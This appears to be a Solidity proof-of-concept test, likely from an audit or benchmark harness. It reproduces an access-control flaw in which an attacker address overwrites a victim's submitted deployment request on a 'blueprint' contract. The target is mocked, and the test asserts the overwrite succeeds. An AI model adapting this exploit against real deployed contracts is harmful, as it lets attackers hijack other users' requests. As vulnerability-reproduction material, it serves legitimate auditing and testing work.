// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 pid = bytes32(uint256(1));
        bytes32 requestID = _createRequest(victim, pid);
        _pickup(victim, pid, requestID);
        bool ok = _attemptOverwrite(attacker, pid, requestID);
        assertTrue(ok, "overwrite did not succeed");
    }

    function _createRequest(address user, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "http://example.com");
    }

    function _pickup(address user, bytes32 pid, bytes32 requestID) private {
        vm.prank(user);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _attemptOverwrite(address attacker, bytes32 pid, bytes32 requestID) private returns (bool) {
        vm.prank(attacker);
        bytes memory data = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, requestID);
        return _bypass("attackerOverwritesPickup", address(blueprint), data);
    }
}
